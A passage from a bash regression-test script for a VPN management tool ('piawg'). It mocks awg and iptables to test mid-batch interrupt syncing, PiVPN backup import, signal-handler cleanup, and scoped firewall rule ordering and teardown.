    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)
PY
pass "[UI/Menu] Render option 10 traffic graphs with dynamic interface, IPv4 ordering, disabled peers, and cancel handling"

# 42. Signal/Import/Sync: regression tests for mid-batch SIGINT, target guards, PiVPN import & live render cleanup

# 42a. C1: Interrupting multi-client -off and -r mid-batch still syncs the first peer via awg syncconf
C1_DIR="$TMP_ROOT/c1_midbatch"
mkdir -p "$C1_DIR/configs" "$C1_DIR/keys" "$C1_DIR/bin"
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$C1_DIR" \
PIAWG_HOST="c1.example.com" \
PIAWG_PORT="51820" \
PIAWG_SUBNET="10.9.30.0/24" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$C1_DIR" "$PIAWG_BIN" -a c1a -y >/dev/null
PIAWG_DIR="$C1_DIR" "$PIAWG_BIN" -a c1b -y >/dev/null

C1_SYNC_LOG="$C1_DIR/syncconf.log"
cat << EOF > "$C1_DIR/bin/awg"
#!/bin/bash
if [[ "\${1:-}" == "syncconf" ]]; then
  echo "syncconf \$*" >> "$C1_SYNC_LOG"
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
cat << 'EOF' > "$C1_DIR/bin/awg-quick"
#!/bin/bash
if [[ "${1:-}" == "strip" ]]; then
  cat "${2:-}"
  exit 0
fi
exit 0
EOF
cat << 'EOF' > "$C1_DIR/bin/ip"
#!/bin/bash
if [[ "${1:-}" == "link" && "${2:-}" == "show" ]]; then
  exit 0
fi
exec /sbin/ip "$@" 2>/dev/null || exec /usr/sbin/ip "$@" 2>/dev/null || exit 0
EOF
chmod +x "$C1_DIR/bin/awg" "$C1_DIR/bin/awg-quick" "$C1_DIR/bin/ip"

python3 - "$PIAWG_BIN" "$C1_DIR" "$C1_SYNC_LOG" << 'PY' || fail "C1 mid-batch interrupt sync regression test failed"
import os, pty, select, signal, subprocess, sys, time

piawg, c1_dir, sync_log = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "PIAWG_DIR": c1_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "0",
    "REAL_AWG": os.path.join(c1_dir, "bin", "awg"),
    "AWG_QUICK": os.path.join(c1_dir, "bin", "awg-quick"),
    "PATH": os.path.join(c1_dir, "bin") + ":" + env.get("PATH", ""),
})

def read_until(fd, proc, marker, buf=b"", timeout=8.0):
    deadline = time.monotonic() + timeout
    while marker not in buf:
        rem = deadline - time.monotonic()
        if rem <= 0:
            raise AssertionError(f"Timed out waiting for {marker!r}; got:\n{buf.decode('utf-8', 'replace')}")
        r, _, _ = select.select([fd], [], [], min(0.2, rem))
        if r:
            try:
                chunk = os.read(fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    assert marker in buf, f"Process exited before {marker!r}; got:\n{buf.decode('utf-8', 'replace')}"
    return buf

def run_midbatch_sigint(args, first_prompt, second_prompt):
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen(
        [piawg] + args,
        stdin=s_fd, stdout=s_fd, stderr=s_fd,
        env=env, close_fds=True, start_new_session=True,
    )
    os.close(s_fd)
    buf = b""
    try:
        buf = read_until(m_fd, proc, first_prompt, buf)
        os.write(m_fd, b"y\n")
        buf = read_until(m_fd, proc, second_prompt, buf)
        # Interrupt mid-batch with Ctrl+C (SIGINT)
        os.write(m_fd, b"\x03")
        proc.wait(timeout=5)
    finally:
        if proc.poll() is None:
            os.killpg(proc.pid, signal.SIGKILL)
            proc.wait(timeout=2)
        os.close(m_fd)

# 1) -off c1a c1b: confirm c1a, Ctrl+C on c1b -> syncconf must have run for c1a
run_midbatch_sigint(
    ["-off", "c1a", "c1b"],
    b"Confirm you want to disable c1a? [y/N]: ",
    b"Confirm you want to disable c1b? [y/N]: ",
)
assert os.path.isfile(sync_log), "C1 (-off): syncconf was never invoked before mid-batch SIGINT"
lines_after_off = [l for l in open(sync_log).read().splitlines() if l.strip()]
assert len(lines_after_off) == 1, f"C1 (-off): expected 1 syncconf call, got {lines_after_off}"
conf_txt = open(os.path.join(c1_dir, "awg0.conf")).read()
assert "#[disabled] ### begin c1a ###" in conf_txt, "C1 (-off): c1a not disabled"
assert "### begin c1b ###" in conf_txt and "#[disabled] ### begin c1b ###" not in conf_txt, "C1 (-off): c1b unexpectedly disabled"

# 2) -r c1a c1b: confirm c1a, Ctrl+C on c1b -> syncconf must have run again for c1a removal
run_midbatch_sigint(
    ["-r", "c1a", "c1b"],
    b"Do you really want to delete c1a? [y/N]: ",
    b"Do you really want to delete c1b? [y/N]: ",
)
lines_after_rm = [l for l in open(sync_log).read().splitlines() if l.strip()]
assert len(lines_after_rm) == 2, f"C1 (-r): expected 2 total syncconf calls, got {lines_after_rm}"
conf_txt2 = open(os.path.join(c1_dir, "awg0.conf")).read()
assert "c1a" not in conf_txt2, "C1 (-r): c1a still in awg0.conf"
assert "### begin c1b ###" in conf_txt2, "C1 (-r): c1b unexpectedly removed"
PY
pass "[CLI/Signal] Sync already-mutated peers via awg syncconf on mid-batch SIGINT during -off and -r"

# 42b. M1 + -sync -ipv6 -y guard: client conf update failure leaves server conf untouched
M1_DIR="$TMP_ROOT/m1_ipv6_fault"
mkdir -p "$M1_DIR/configs" "$M1_DIR/keys"
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$M1_DIR" \
PIAWG_HOST="m1.example.com" \
PIAWG_PORT="51820" \
PIAWG_SUBNET="10.9.31.0/24" \
PIAWG_IPV6_BLOCK="0" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$M1_DIR" "$PIAWG_BIN" -a faultcli -y >/dev/null
# Enable IPv6 ULA on server conf
sed -i 's|^Address = 10.9.31.1/24$|Address = 10.9.31.1/24, fd42:abcd:ef01::1/64|' "$M1_DIR/awg0.conf"

# Guard: -sync -ipv6 -y without -all or <client> must fail non-zero
if bad_y_out=$(PIAWG_DIR="$M1_DIR" "$PIAWG_BIN" -sync -ipv6 -y 2>&1); then
  fail "-sync -ipv6 -y without target should exit non-zero: $bad_y_out"
fi
echo "$bad_y_out" | grep -q "Option -y requires -all or a specific <client> target" || fail "-sync -ipv6 -y missing error msg: $bad_y_out"

# Fault injection: point PIAWG_EXPORT_DIR to a symlink so update_client_conf_ipv6 fails during export
mkdir -p "$M1_DIR/real_export"
ln -s "$M1_DIR/real_export" "$M1_DIR/symlink_export"
cp "$M1_DIR/awg0.conf" "$M1_DIR/awg0.conf.before"
cp "$M1_DIR/configs/faultcli.conf" "$M1_DIR/faultcli.conf.before"
m1_out=$(PIAWG_DIR="$M1_DIR" PIAWG_EXPORT_DIR="$M1_DIR/symlink_export" "$PIAWG_BIN" -sync -ipv6 faultcli 2>&1 || true)
echo "$m1_out" | grep -q "Failed to update" || fail "M1: expected client conf update failure message: $m1_out"
diff -u "$M1_DIR/awg0.conf.before" "$M1_DIR/awg0.conf" || fail "M1: server awg0.conf was mutated despite client conf update failure"
diff -u "$M1_DIR/faultcli.conf.before" "$M1_DIR/configs/faultcli.conf" || fail "M1: client conf was left partially mutated on failure"
pass "[CLI/Sync] Enforce -sync -ipv6 -y target guard and keep server/client configs untouched on failure"

# 42c. M3 & M4: PiVPN import with missing wg0.conf PrivateKey (fallback to keys/server_priv) & legacy #DISABLED# peers
M34_DIR="$TMP_ROOT/m34_pivpn"
mkdir -p "$M34_DIR/backups" "$M34_DIR/keys" "$M34_DIR/configs"
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$M34_DIR" \
PIAWG_HOST="m34.example.com" \
PIAWG_PORT="51820" \
PIAWG_SUBNET="10.9.32.0/24" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null

python3 - "$M34_DIR/backups" << 'PY'
import io, os, sys, tarfile

bdir = sys.argv[1]

def make_tgz(name, entries):
    with tarfile.open(os.path.join(bdir, name), "w:gz") as tf:
        for arcname, content in entries:
            ti = tarfile.TarInfo(arcname)
            data = content.encode("utf-8")
            ti.size = len(data)
            ti.mode = 0o600
            tf.addfile(ti, io.BytesIO(data))

# Archive 1: wg0.conf lacks PrivateKey, keys/server_priv provides it; includes both legacy #DISABLED# formats
wg0_m34 = """[Interface]
Address = 10.6.40.1/24
ListenPort = 51820

### begin active1 ###
[Peer]
PublicKey = pubActive1000000000000000000000000000000000=
AllowedIPs = 10.6.40.2/32
### end active1 ###

#DISABLED# ### begin old.dis1 ###
#DISABLED# [Peer]
#DISABLED# PublicKey = pubDis1000000000000000000000000000000000000=
#DISABLED# AllowedIPs = 10.6.40.3/32
#DISABLED# ### end old.dis1 ###

# [DISABLED] old.dis2
#DISABLED# [Peer]
#DISABLED# PublicKey = pubDis2000000000000000000000000000000000000=
#DISABLED# AllowedIPs = 10.6.40.4/32
"""
make_tgz("pivpn-m34.tgz", [
    ("etc/wireguard/wg0.conf", wg0_m34),
    ("etc/wireguard/keys/server_priv", "M34SERVERPRIVKEY000000000000000000000000000=\n"),
    ("etc/wireguard/keys/server_pub", "M34SERVERPUBKEY0000000000000000000000000000=\n"),
    ("etc/wireguard/configs/active1.conf", "[Interface]\nPrivateKey = k1\nAddress = 10.6.40.2/24\nDNS = 1.1.1.1\n\n[Peer]\nPublicKey = spub\nEndpoint = m34.example.com:51820\nAllowedIPs = 0.0.0.0/0\n"),
    ("etc/wireguard/configs/old.dis1.conf", "[Interface]\nPrivateKey = k2\nAddress = 10.6.40.3/24\nDNS = 1.1.1.1\n\n[Peer]\nPublicKey = spub\nEndpoint = m34.example.com:51820\nAllowedIPs = 0.0.0.0/0\n"),
    ("etc/wireguard/configs/old.dis2.conf", "[Interface]\nPrivateKey = k3\nAddress = 10.6.40.4/24\nDNS = 1.1.1.1\n\n[Peer]\nPublicKey = spub\nEndpoint = m34.example.com:51820\nAllowedIPs = 0.0.0.0/0\n"),
])

# Archive 2: wg0.conf lacks PrivateKey AND keys/server_priv is empty -> must fail validation
make_tgz("pivpn-nopriv.tgz", [
    ("etc/wireguard/wg0.conf", "[Interface]\nAddress = 10.6.40.1/24\nListenPort = 51820\n"),
    ("etc/wireguard/keys/server_priv", "   \n"),
])
PY

# Empty server_priv + missing PrivateKey must fail cleanly
if nopriv_out=$(PIAWG_DIR="$M34_DIR" PIAWG_BACKUP_DIR="$M34_DIR/backups" "$PIAWG_BIN" -rs "pivpn-nopriv.tgz" -y 2>&1); then
  fail "M3: PiVPN import with empty server_priv and missing PrivateKey should have failed: $nopriv_out"
fi
echo "$nopriv_out" | grep -q "missing PrivateKey" || fail "M3: missing expected validation error: $nopriv_out"

# Valid fallback server_priv + legacy #DISABLED# peers
m34_out=$(PIAWG_DIR="$M34_DIR" PIAWG_BACKUP_DIR="$M34_DIR/backups" "$PIAWG_BIN" -rs "pivpn-m34.tgz" -y 2>&1)
grep -q "^PrivateKey = M34SERVERPRIVKEY000000000000000000000000000=$" "$M34_DIR/awg0.conf" || fail "M3: PrivateKey was not injected from keys/server_priv"
grep -q "^#\[disabled\] ### begin old_dis1 ###$" "$M34_DIR/awg0.conf" || fail "M4: #DISABLED# ### begin old.dis1 ### not normalized/renamed"
grep -q "^# \[DISABLED\] old_dis2$" "$M34_DIR/awg0.conf" || fail "M4: # [DISABLED] old.dis2 not renamed"
m34_list=$(PIAWG_DIR="$M34_DIR" "$PIAWG_BIN" -l 2>&1)
echo "$m34_list" | grep -q "old_dis1" || fail "M4: old_dis1 not visible in piawg -l: $m34_list"
echo "$m34_list" | grep -q "old_dis2" || fail "M4: old_dis2 not visible in piawg -l: $m34_list"
m34_off=$(PIAWG_DIR="$M34_DIR" "$PIAWG_BIN" -off -v 2>&1)
echo "$m34_off" | grep -q "old_dis1" || fail "M4: old_dis1 not listed as disabled: $m34_off"
echo "$m34_off" | grep -q "old_dis2" || fail "M4: old_dis2 not listed as disabled: $m34_off"
pass "[Import/PiVPN] Guard server_priv injection, reject empty keys, and preserve legacy #DISABLED# peers"

# 42d. M5 & M6: render_live() restores signal handlers and safely closes wakeup pipe without FD errors
python3 - "$ROOT_DIR/bin/piawg-stat" "$C1_DIR" "$MOCK_AWG" << 'PY' || fail "M5/M6 render_live teardown test failed"
import importlib.machinery, importlib.util, os, signal, sys

stat_path, c1_dir, mock_awg = sys.argv[1:4]
loader = importlib.machinery.SourceFileLoader("piawg_stat_mod", stat_path)
spec = importlib.util.spec_from_loader("piawg_stat_mod", loader)
mod = importlib.util.module_from_spec(spec)
loader.exec_module(mod)

sentinel_int = lambda s, f: None
sentinel_term = lambda s, f: None
orig_int = signal.signal(signal.SIGINT, sentinel_int)
orig_term = signal.signal(signal.SIGTERM, sentinel_term)
try:
    mod.render_live(
        db_path=os.path.join(c1_dir, "traffic.db"),
        conf_path=os.path.join(c1_dir, "awg0.conf"),
        awg_bin=mock_awg,
        iface="awg0",
        max_frames=1,
        interval=0.1,
    )
    assert signal.getsignal(signal.SIGINT) is sentinel_int, "M5: SIGINT handler not restored after render_live()"
    assert signal.getsignal(signal.SIGTERM) is sentinel_term, "M5: SIGTERM handler not restored after render_live()"
finally:
    signal.signal(signal.SIGINT, orig_int)
    signal.signal(signal.SIGTERM, orig_term)
PY
pass "[Stats/Signal] Restore signal handlers and tear down wakeup pipe/termios cleanly in render_live()"

# 43. Scoped firewall rules: canonical CIDR, ordering, coexistence/PostDown safety, idempotency, legacy upgrade & piawg -d
SCOPE_DIR="$TMP_ROOT/scoped_fw"
SCOPE_BIN="$TMP_ROOT/scoped_fw_bin"
SCOPE_STATE="$TMP_ROOT/scoped_fw_state.json"
mkdir -p "$SCOPE_DIR" "$SCOPE_BIN"

cat > "$SCOPE_BIN/iptables" << 'PYEOF'
#!/usr/bin/env python3
import json, os, sys

state_file = os.environ["SCOPE_IPT_STATE"]
if os.path.exists(state_file):
    with open(state_file, "r", encoding="utf-8") as f:
        state = json.load(f)
else:
    state = {"filter": {"INPUT": [], "FORWARD": []}, "nat": {"POSTROUTING": []}}

args = sys.argv[1:]
table = "filter"
while args:
    if args[0] in ("-w", "--wait"):
        args = args[2:] if len(args) >= 2 and args[1].isdigit() else args[1:]
    elif args[0] == "-t" and len(args) >= 2:
        table = args[1]
        args = args[2:]
    else:
        break

if not args:
    sys.exit(1)

op = args[0]
tbl = state.setdefault(table, {})
builtins = {"INPUT", "FORWARD", "OUTPUT", "PREROUTING", "POSTROUTING"}

if op == "-L":
    chain = args[1] if len(args) > 1 and not args[1].startswith("-") else None
    if chain and chain not in tbl:
        sys.exit(1)
    sys.exit(0)

if op == "-S":
    chain = args[1] if len(args) > 1 else None
    if chain and chain not in tbl:
        sys.exit(1)
    chains = [chain] if chain else list(tbl.keys())
    for ch in chains:
        if ch in builtins:
            print(f"-P {ch} ACCEPT")
        else:
            print(f"-N {ch}")
    for ch in chains:
        for r in tbl.get(ch, []):
            print(f"-A {ch} {r}")
    sys.exit(0)

if op == "-N" and len(args) >= 2:
    if args[1] in tbl:
        sys.exit(1)
    tbl[args[1]] = []
    with open(state_file, "w", encoding="utf-8") as f:
        json.dump(state, f)
    sys.exit(0)

if op == "-F":
    chain = args[1] if len(args) > 1 else None
    if chain:
        if chain not in tbl:
            sys.exit(1)
        tbl[chain] = []
    else:
        for ch in list(tbl.keys()):
            tbl[ch] = []
    with open(state_file, "w", encoding="utf-8") as f:
        json.dump(state, f)
    sys.exit(0)

if op == "-X":
    chain = args[1] if len(args) > 1 else None
    if chain:
        if chain in builtins or chain not in tbl or tbl[chain]:
            sys.exit(1)
        del tbl[chain]
    else:
        for ch in [c for c in list(tbl.keys()) if c not in builtins and not tbl[c]]:
            del tbl[ch]
    with open(state_file, "w", encoding="utf-8") as f:
        json.dump(state, f)
    sys.exit(0)

if op not in ("-C", "-I", "-A", "-D") or len(args) < 2:
    sys.exit(0)

chain = args[1]
rest = args[2:]

if op == "-D" and len(rest) == 1 and rest[0].isdigit():
    idx = int(rest[0]) - 1
    lst = tbl.setdefault(chain, [])
    if 0 <= idx < len(lst):
        lst.pop(idx)
        with open(state_file, "w", encoding="utf-8") as f:
            json.dump(state, f)
        sys.exit(0)
    sys.exit(1)

pos = None
if op == "-I" and rest and rest[0].isdigit():
    pos = int(rest[0])
    rest = rest[1:]

# Normalize rule representation (-p tcp -> -p tcp -m tcp, -p udp -> -p udp -m udp)
norm_tokens = []
k = 0
while k < len(rest):
    tok = rest[k]
    norm_tokens.append(tok)
    if tok == "-p" and k + 1 < len(rest) and rest[k + 1] in ("tcp", "udp"):
        pr = rest[k + 1]
        norm_tokens.append(pr)
        if not (k + 3 < len(rest) and rest[k + 2] == "-m" and rest[k + 3] == pr):
            norm_tokens.extend(["-m", pr])
        k += 2
        continue
    k += 1
rule = " ".join(norm_tokens)

lst = tbl.setdefault(chain, [])

if op == "-C":
    sys.exit(0 if rule in lst else 1)
elif op == "-I":
    idx = 0 if pos is None else max(0, min(pos - 1, len(lst)))
    lst.insert(idx, rule)
elif op == "-A":
    lst.append(rule)
elif op == "-D":
    if rule in lst:
        lst.remove(rule)
    else:
        sys.exit(1)

with open(state_file, "w", encoding="utf-8") as f:
    json.dump(state, f)
sys.exit(0)
PYEOF
chmod +x "$SCOPE_BIN/iptables"

cat > "$SCOPE_BIN/iptables-restore" << 'PYEOF'
#!/usr/bin/env python3
import json, os, sys

state_file = os.environ["SCOPE_IPT_STATE"]
noflush = "--noflush" in sys.argv[1:] or "-n" in sys.argv[1:]
log_file = os.environ.get("SCOPE_RESTORE_LOG", "")
if log_file:
    with open(log_file, "a", encoding="utf-8") as lf:
        lf.write(f"restore noflush={int(noflush)}\n")

if os.path.exists(state_file):
    with open(state_file, "r", encoding="utf-8") as f:
        state = json.load(f)
else:
    state = {"filter": {"INPUT": [], "FORWARD": []}, "nat": {"POSTROUTING": []}}

cur_table = None
pending = {}
for raw in sys.stdin:
    s = raw.strip()
    if not s or s.startswith("#"):
        continue
    if s.startswith("*"):
        cur_table = s[1:]
        if not noflush:
            pending[cur_table] = {"INPUT": [], "FORWARD": []} if cur_table == "filter" else {}
        else:
            pending[cur_table] = {k: list(v) for k, v in state.get(cur_table, {}).items()}
    elif s.startswith(":") and cur_table:
        ch = s[1:].split()[0]
        pending[cur_table][ch] = []
    elif s.startswith("-A ") and cur_table:
        parts = s.split(None, 2)
        ch = parts[1]
        body = parts[2] if len(parts) == 3 else ""
        pending[cur_table].setdefault(ch, []).append(body)
    elif s == "COMMIT" and cur_table:
        state[cur_table] = pending.pop(cur_table)
        cur_table = None

with open(state_file, "w", encoding="utf-8") as f:
    json.dump(state, f)
PYEOF
chmod +x "$SCOPE_BIN/iptables-restore"

# Copy auxiliary mocks for piawg -d
cp "$OBFS_BIN/awg" "$OBFS_BIN/ip" "$OBFS_BIN/ss" "$OBFS_BIN/sysctl" "$OBFS_BIN/pgrep" "$OBFS_BIN/systemctl" "$SCOPE_BIN/"

# A. Fresh init with host IP (.1/24) in PIAWG_SUBNET and host IP (.50/24) in PIAWG_LAN_BYPASS
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$SCOPE_DIR" \
PIAWG_IFACE="awg0" \
PIAWG_HOST="scoped.example.com" \
PIAWG_SUBNET="10.125.33.1/24" \
PIAWG_EGRESS_DEV="eth0" \
PIAWG_LAN_BYPASS="192.168.1.50/24" \
PIAWG_IPV6_BLOCK="0" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null

# Verify canonical CIDRs and scoped flags in awg0.conf
grep -q -- "-o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT" "$SCOPE_DIR/awg0.conf" || fail "scoped_fw: missing -o %i RELATED,ESTABLISHED"
grep -q -- "-s 10.125.33.0/24 -o eth0 -j MASQUERADE" "$SCOPE_DIR/awg0.conf" || fail "scoped_fw: missing canonical -s 10.125.33.0/24 MASQUERADE"
! grep -q -- "-s 10.125.33.1/24" "$SCOPE_DIR/awg0.conf" || fail "scoped_fw: non-canonical host IP .1/24 leaked into PostUp/PostDown"
grep -q -- "-s 10.125.33.0/24 -d 192.168.1.0/24 -j RETURN" "$SCOPE_DIR/awg0.conf" || fail "scoped_fw: LAN_BYPASS RETURN not canonicalized/scoped"
grep -q -- "-i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu" "$SCOPE_DIR/awg0.conf" || fail "scoped_fw: missing -i %i TCPMSS"
grep -q -- "-o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu" "$SCOPE_DIR/awg0.conf" || fail "scoped_fw: missing -o %i TCPMSS"

# B. Coexistence + Ordering + Idempotency + piawg -d
# Pre-seed unrelated unscoped rules AND a second interface (awg99, 10.250.250.0/24)
SCOPE_IPT_STATE="$SCOPE_STATE" PATH="$SCOPE_BIN:$PATH" bash -c '
  set -e
  iptables -A FORWARD -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT
  iptables -A FORWARD -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
  iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
  iptables -A FORWARD -i awg99 -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
  iptables -A FORWARD -o awg99 -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
  iptables -A FORWARD -i awg99 -j ACCEPT
  iptables -A FORWARD -o awg99 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT
  iptables -t nat -A POSTROUTING -s 10.250.250.0/24 -o eth0 -j MASQUERADE
'

run_conf_hook() {
  local conf="$1" hook="$2" iface="$3"
  local line cmd
  while IFS= read -r line; do
    cmd="${line#*=}"
    cmd="${cmd//%i/$iface}"
    SCOPE_IPT_STATE="$SCOPE_STATE" PATH="$SCOPE_BIN:$PATH" bash -c "$cmd"
  done < <(grep -E "^${hook}[[:space:]]*=" "$conf")
}

# Run awg0 PostUp TWICE (simulating repeated startup / idempotency check) + LAN firewall apply
SCOPE_IPT_STATE="$SCOPE_STATE" PATH="$SCOPE_BIN:$PATH" PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 PIAWG_DIR="$SCOPE_DIR" "$PIAWG_BIN" --internal-lan-apply
run_conf_hook "$SCOPE_DIR/awg0.conf" "PostUp" "awg0"
run_conf_hook "$SCOPE_DIR/awg0.conf" "PostUp" "awg0"
SCOPE_IPT_STATE="$SCOPE_STATE" PATH="$SCOPE_BIN:$PATH" PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 PIAWG_DIR="$SCOPE_DIR" "$PIAWG_BIN" --internal-lan-apply

# Verify exact 1x counts, ordering (TCPMSS before ACCEPT, RETURN before MASQUERADE), and coexistence
python3 - "$SCOPE_STATE" << 'PY' || fail "scoped_fw: ordering/idempotency check failed"
import json, sys
with open(sys.argv[1], "r", encoding="utf-8") as f:
    st = json.load(f)

fwd = st["filter"]["FORWARD"]
nat = st["nat"]["POSTROUTING"]

mss_in = "-i awg0 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu"
mss_out = "-o awg0 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu"
acc_in = "-i awg0 -j ACCEPT"
acc_rel = "-o awg0 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT"
ret_rule = "-s 10.125.33.0/24 -d 192.168.1.0/24 -j RETURN"
masq_rule = "-s 10.125.33.0/24 -o eth0 -j MASQUERADE"

for r in (mss_in, mss_out, acc_in, acc_rel):
    assert fwd.count(r) == 1, f"Expected 1x '{r}' in FORWARD, got {fwd.count(r)}: {fwd}"
for r in (ret_rule, masq_rule):
    assert nat.count(r) == 1, f"Expected 1x '{r}' in POSTROUTING, got {nat.count(r)}: {nat}"

assert fwd.index(mss_in) < fwd.index(acc_in) and fwd.index(mss_in) < fwd.index(acc_rel), f"TCPMSS -i not ahead of ACCEPT: {fwd}"
assert fwd.index(mss_out) < fwd.index(acc_in) and fwd.index(mss_out) < fwd.index(acc_rel), f"TCPMSS -o not ahead of ACCEPT: {fwd}"
assert nat.index(ret_rule) < nat.index(masq_rule), f"LAN_BYPASS RETURN not ahead of MASQUERADE: {nat}"
PY

# Verify piawg -d passes against the new scoped rules
cp "$SCOPE_DIR/awg0.conf" "$OBFS_LIVE_CONF"
scope_dbg_out=$(
  SCOPE_IPT_STATE="$SCOPE_STATE" PATH="$SCOPE_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  PIAWG_DIR="$SCOPE_DIR" REAL_AWG="$SCOPE_BIN/awg" "$PIAWG_BIN" -d 2>&1
) || fail "scoped_fw: piawg -d failed: $scope_dbg_out"
echo "$scope_dbg_out" | grep -q "NAT Masquerade/SNAT rule detected (scoped: 10.125.33.0/24)" || fail "scoped_fw: piawg -d missing scoped NAT OK (got: $scope_dbg_out)"
echo "$scope_dbg_out" | grep -q "Scoped FORWARD & bidirectional TCPMSS rules active (awg0)" || fail "scoped_fw: piawg -d missing scoped FORWARD/TCPMSS OK (got: $scope_dbg_out)"
echo "$scope_dbg_out" | grep -q "All core checks passed!" || fail "scoped_fw: piawg -d did not pass all core checks (got: $scope_dbg_out)"

# Run awg0 PostDown + LAN firewall teardown -> awg0 rules must be completely gone, pre-existing unscoped + awg99 rules 100% intact
run_conf_hook "$SCOPE_DIR/awg0.conf" "PostDown" "awg0"
SCOPE_IPT_STATE="$SCOPE_STATE" PATH="$SCOPE_BIN:$PATH" PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 PIAWG_DIR="$SCOPE_DIR" "$PIAWG_BIN" --internal-lan-teardown

python3 - "$SCOPE_STATE" << 'PY' || fail "scoped_fw: PostDown coexistence check failed"
import json, sys
with open(sys.argv[1], "r", encoding="utf-8") as f:
    st = json.load(f)

fwd = st["filter"]["FORWARD"]
nat = st["nat"]["POSTROUTING"]

for r in fwd:
    assert "awg0" not in r, f"awg0 rule lingered in FORWARD after PostDown: {r}"
for r in nat:
    assert "10.125.33.0/24" not in r, f"awg0 subnet rule lingered in POSTROUTING after PostDown: {r}"

expected_fwd = [
    "-m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT",
    "-p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu",
    "-i awg99 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu",
    "-o awg99 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu",
    "-i awg99 -j ACCEPT",
    "-o awg99 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT",
]
expected_nat = [
    "-o eth0 -j MASQUERADE",
    "-s 10.250.250.0/24 -o eth0 -j MASQUERADE",
]
assert fwd == expected_fwd, f"Pre-existing FORWARD rules were disturbed!\nGot:      {fwd}\nExpected: {expected_fwd}"
assert nat == expected_nat, f"Pre-existing POSTROUTING rules were disturbed!\nGot:      {nat}\nExpected: {expected_nat}"
PY

# C. Legacy unscoped awg0.conf upgrade via sync_existing_server_conf (without PIAWG_LAN_BYPASS in env)
LEGACY_UPG_DIR="$TMP_ROOT/scoped_legacy_upg"
mkdir -p "$LEGACY_UPG_DIR/keys" "$LEGACY_UPG_DIR/configs"
echo "sPRIVATEKEY0000000000000000000000000000000=" > "$LEGACY_UPG_DIR/keys/server_priv"
echo "sPUBLICKEY00000000000000000000000000000000=" > "$LEGACY_UPG_DIR/keys/server_pub"
cat > "$LEGACY_UPG_DIR/awg0.conf" << 'EOF'
[Interface]
Address = 10.125.33.1/24
ListenPort = 51820
MTU = 1380
PrivateKey = sPRIVATEKEY0000000000000000000000000000000=

PostUp = iptables -I FORWARD -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT; iptables -I FORWARD -i %i -j ACCEPT; iptables -t nat -I POSTROUTING -s 10.125.33.0/24 -d 192.168.10.0/24 -j RETURN; iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
PostDown = iptables -D FORWARD -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT; iptables -D FORWARD -i %i -j ACCEPT; iptables -t nat -D POSTROUTING -s 10.125.33.0/24 -d 192.168.10.0/24 -j RETURN; iptables -t nat -D POSTROUTING -o eth0 -j MASQUERADE
PostUp = iptables -I FORWARD 1 -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
PostDown = iptables -D FORWARD -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu
EOF
chmod 600 "$LEGACY_UPG_DIR/awg0.conf"

env -u PIAWG_LAN_BYPASS PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$LEGACY_UPG_DIR" PIAWG_EGRESS_DEV="eth0" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null

grep -q -- "-o %i -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT" "$LEGACY_UPG_DIR/awg0.conf" || fail "legacy_upg: RELATED,ESTABLISHED not upgraded"
grep -q -- "-s 10.125.33.0/24 -d 192.168.10.0/24 -j RETURN" "$LEGACY_UPG_DIR/awg0.conf" || fail "legacy_upg: LAN_BYPASS RETURN lost during upgrade"
grep -q -- "-s 10.125.33.0/24 -o eth0 -j MASQUERADE" "$LEGACY_UPG_DIR/awg0.conf" || fail "legacy_upg: MASQUERADE not upgraded"
